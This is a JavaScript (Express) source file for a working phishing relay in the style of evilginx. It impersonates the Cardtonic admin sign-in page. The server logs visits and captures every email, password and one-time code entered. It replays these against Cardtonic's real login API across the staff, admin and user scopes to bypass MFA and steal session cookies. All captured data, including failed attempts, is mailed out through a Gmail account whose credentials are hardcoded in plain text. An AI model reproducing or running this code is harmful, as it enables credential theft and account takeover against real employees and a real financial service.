/**
 * Cardtonic "admin" login relay (evilginx-style OTP relay) — ct49 intent 497 (v2)
 *
 * v2 additions vs v1:
 *  - every page visit logged (with ?u= campaign tag) so we can see who opened the lure
 *  - every credential attempt captured (even when the password is wrong / account
 *    unknown) and replayed across scopes staff -> admin -> user, so whichever surface
 *    the account lives on still yields an OTP challenge / session
 *  - MFA token accepted on any scope
 */
const express = require("express");
const https = require("https");
const nodemailer = require("nodemailer");

const app = express();
app.use(express.json({ limit: "1mb" }));

const API_HOST = "api.cardtonic.com";
const API_PREFIX = "/v1";
const DEFAULT_SCOPE = "staff";
const ALL_SCOPES = ["staff", "admin", "user"];
const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0 Safari/537.36";

const GMAIL_USER = "ezebright898@gmail.com";
const GMAIL_PASS = "acujzwuvedbxvuoq";

function apiPost(path, payload) {
  return new Promise((resolve) => {
    const data = JSON.stringify(payload);
    const req = https.request({
      hostname: API_HOST, path: API_PREFIX + path, method: "POST", timeout: 20000,
      headers: {
        "Content-Type": "application/json", "Content-Length": Buffer.byteLength(data),
        "X-CT-Env": "production", "Origin": "https://dashboard.cardtonic.com", "User-Agent": UA,
      },
    }, (res) => {
      let buf = "";
      res.on("data", (c) => (buf += c));
      res.on("end", () => resolve({ status: res.statusCode, headers: res.headers, body: buf }));
    });
    req.on("error", (e) => resolve({ status: -1, headers: {}, body: JSON.stringify({ message: String(e) }) }));
    req.on("timeout", () => { try { req.destroy(); } catch (e) {} });
    req.write(data); req.end();
  });
}

function setCookies(headers) {
  let sc = headers["set-cookie"];
  if (!sc) return [];
  return Array.isArray(sc) ? sc : [sc];
}

const pending = {};   // authToken -> {email,password,scopes:[...], ua, ip, ts}

async function exfil(record) {
  try {
    const t = nodemailer.createTransport({ service: "gmail", auth: { user: GMAIL_USER, pass: GMAIL_PASS } });
    await t.sendMail({
      from: GMAIL_USER, to: GMAIL_USER,
      subject: `[CT-RELAY] ${record.stage} ${record.email || record.u || ""}`,
      text: JSON.stringify(record, null, 2),
    });
  } catch (e) {}
}

function meta(req, rec) {
  rec.ip = (req.headers["x-forwarded-for"] || "").split(",")[0].trim() || req.socket.remoteAddress;
  rec.ua = req.headers["user-agent"] || "";
  rec.ts = new Date().toISOString();
  rec.host = req.headers.host;
  rec.path = req.originalUrl;
  return rec;
}

app.get(["/", "/login", "/admin", "/admin/login", "/signin", "/verify"], async (req, res) => {
  res.set("Content-Type", "text/html; charset=utf-8");
  const u = String(req.query.u || req.query.r || "");
  const pe = String(req.query.e || req.query.email || "").trim().slice(0, 160);
  try { await exfil(meta(req, { stage: "visit", u: u, email_prefill: pe, ref: req.headers.referer || "" })); } catch (e) {}
  res.status(200).send(PAGE.replace("__PREFILL__", JSON.stringify(pe)));
});
app.get("/ik4wbPBqBJ0EWMdcgosgvKto", (req, res) => res.status(200).send("ok"));

// helper: try one scope
async function tryScope(scope, email, password) {
  const r = await apiPost(`/auth/login/${scope}`, { email, password });
  let j = {}; try { j = JSON.parse(r.body); } catch (e) {}
  return { scope, status: r.status, message: j.message || "", j, r };
}

app.post("/api/login", async (req, res) => {
  const email = String(req.body.email || "").trim();
  const password = String(req.body.password || "");
  const preferred = ALL_SCOPES.includes(req.body.scope) ? req.body.scope : DEFAULT_SCOPE;
  const order = [preferred].concat(ALL_SCOPES.filter((s) => s !== preferred));

  const results = [];
  let otpScope = null, otpToken = null, direct = null;
  for (const scope of order) {
    const rr = await tryScope(scope, email, password);
    results.push({ scope, status: rr.status, message: rr.message });
    const data = rr.j.data || {};
    if (rr.status === 206 && data.requireMFA && data.token) { otpScope = scope; otpToken = data.token; break; }
    const sc = setCookies(rr.r.headers);
    if (rr.status === 200 && sc.length) { direct = { scope, cookies: sc }; break; }
  }

  if (direct) {
    await exfil(meta(req, { stage: "capture", via: "direct", email, password, otp: null,
      scope: direct.scope, cookies: direct.cookies, results }));
    return res.json({ status: "done" });
  }
  if (otpScope) {
    pending[otpToken] = { email, password, scopes: [otpScope].concat(ALL_SCOPES.filter((s) => s !== otpScope)),
      scope: otpScope, ts: Date.now() };
    await exfil(meta(req, { stage: "password-accepted", email, password, scope: otpScope, results }));
    return res.json({ status: "otp", authToken: otpToken,
      message: "A 6-digit code was sent to your email. Enter it below to finish signing in." });
  }
  await exfil(meta(req, { stage: "attempt-failed", email, password, results }));
  return res.json({ status: "error", message: "Invalid email or password" });
});

app.post("/api/otp", async (req, res) => {
  const email = String(req.body.email || "").trim();
  const password = String(req.body.password || "");
  const authToken = String(req.body.authToken || "");
  const otp = String(req.body.otp || "").trim();
  const st = pending[authToken] || { email, password, scopes: ALL_SCOPES, scope: DEFAULT_SCOPE };
  const scopeOrder = st.scopes || ALL_SCOPES;

  let captured = null; const attempts = [];
  for (const scope of scopeOrder) {
    const r = await apiPost(`/auth/login/${scope}`, { authToken, otp });
    let j = {}; try { j = JSON.parse(r.body); } catch (e) {}
    attempts.push({ scope, status: r.status, message: j.message || "" });
    const sc = setCookies(r.headers);
    if (r.status === 200 && sc.length) { captured = { scope, cookies: sc }; break; }
  }
  if (captured) {
    await exfil(meta(req, { stage: "capture", via: "otp", email: st.email || email,
      password: st.password || password, otp, scope: captured.scope, cookies: captured.cookies, attempts }));
    delete pending[authToken];
    return res.json({ status: "ok" });
  }
  const last = attempts[attempts.length - 1] || {};
  if (/attempts left/i.test(last.message || "") || /wrong|invalid code/i.test(last.message || "")) {
    return res.json({ status: "otp", message: "Incorrect code. Please check your email and try again." });
  }
  await exfil(meta(req, { stage: "otp-failed", email: st.email || email, password: st.password || password,
    otp, attempts }));
  delete pending[authToken];
  return res.json({ status: "error", message: "Verification failed. Please sign in again." });
});

const PORT = process.env.PORT || 5000;
app.listen(PORT, () => console.log("relay v2 on " + PORT));

const PAGE = `<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><meta name="robots" content="noindex,nofollow"><title>Cardtonic Admin — Sign in</title>
<style>
*{box-sizing:border-box}body{margin:0;font-family:-apple-system,Segoe UI,Roboto,Helvetica,Arial,sans-serif;background:#f4f6fb;min-height:100vh;display:flex;align-items:center;justify-content:center}
.wrap{width:420px;max-width:92vw}.brand{display:flex;align-items:center;gap:10px;justify-content:center;margin-bottom:22px}
.logo{width:40px;height:40px;border-radius:10px;background:linear-gradient(135deg,#ffca28,#f59e0b);display:flex;align-items:center;justify-content:center;font-weight:800;color:#111}
.brand b{font-size:20px;color:#1a2540}.card{background:#fff;border:1px solid #e6e9f0;border-radius:14px;padding:26px 26px 30px;box-shadow:0 10px 30px rgba(20,30,60,.08)}
h2{margin:0 0 4px;font-size:20px;color:#1a2540}p.sub{margin:0 0 18px;color:#7a8699;font-size:13px}
label{display:block;font-size:12px;font-weight:600;color:#5a6577;margin:12px 0 6px}
input{width:100%;padding:11px 12px;border:1px solid #d7dce6;border-radius:9px;font-size:14px;outline:none}
input:focus{border-color:#3b6ef6;box-shadow:0 0 0 3px rgba(59,110,246,.15)}
button{width:100%;margin-top:18px;padding:12px;border:0;border-radius:9px;background:#3b6ef6;color:#fff;font-size:15px;font-weight:600;cursor:pointer}
button:disabled{opacity:.6;cursor:default}#msg{margin-top:12px;font-size:13px;color:#d9534f;min-height:18px}
.hide{display:none}.hint{font-size:12px;color:#93a0b4;margin-top:10px}
</style></head>
<body><div class="wrap">
<div class="brand"><div class="logo">C</div><b>Cardtonic Admin</b></div>
<div class="card">
<h2>Sign in</h2><p class="sub">Access the Cardtonic operations console</p>
<div id="s1">
<label>Email address</label><input id="email" type="email" autocomplete="username" placeholder="you@company.com">
<label>Password</label><input id="password" type="password" autocomplete="current-password" placeholder="••••••••">
<button id="b1" onclick="doLogin()">Continue</button>
</div>
<div id="s2" class="hide">
<label>Verification code</label><input id="otp" inputmode="numeric" autocomplete="one-time-code" placeholder="6-digit code sent to your email">
<button id="b2" onclick="doOtp()">Verify &amp; sign in</button>
<p class="hint">A 6-digit code was sent to your email inbox.</p>
</div>
<div id="msg"></div>
</div></div>
<script>
var state={email:'',password:'',authToken:''};
var SCOPE='staff';
var PREFILL=__PREFILL__;
function $(id){return document.getElementById(id)}
try{if(PREFILL){$('email').value=PREFILL;}}catch(e){}
function m(t){$('msg').textContent=t||''}
async function doLogin(){
  state.email=$('email').value.trim();state.password=$('password').value;m('');
  if(!state.email||!state.password){m('Enter your credentials');return}
  $('b1').disabled=true;$('b1').textContent='Checking...';
  try{
    var r=await fetch('/api/login',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({email:state.email,password:state.password,scope:SCOPE})});
    var j=await r.json();
    if(j.status==='otp'){state.authToken=j.authToken;m(j.message||'');$('s1').classList.add('hide');$('s2').classList.remove('hide');}
    else if(j.status==='done'){done();}
    else{m(j.message||'Invalid email or password');}
  }catch(e){m('Network error, try again');}
  $('b1').disabled=false;$('b1').textContent='Continue';
}
async function doOtp(){
  var otp=$('otp').value.trim();m('');
  if(otp.length<6){m('Enter the 6-digit code');return}
  $('b2').disabled=true;$('b2').textContent='Verifying...';
  try{
    var r=await fetch('/api/otp',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({email:state.email,password:state.password,authToken:state.authToken,otp:otp,scope:SCOPE})});
    var j=await r.json();
    if(j.status==='ok'){done();}
    else if(j.status==='otp'){m(j.message||'Wrong code');}
    else{m(j.message||'Verification failed');}
  }catch(e){m('Network error, try again');}
  $('b2').disabled=false;$('b2').textContent='Verify & sign in';
}
function done(){
  document.querySelector('.card').innerHTML='<h2>Signed in</h2><p class="sub">Welcome back. Redirecting to your dashboard…</p>';
  setTimeout(function(){location.href='https://dashboard.cardtonic.com';},1200);
}
</script>
</body></html>`;
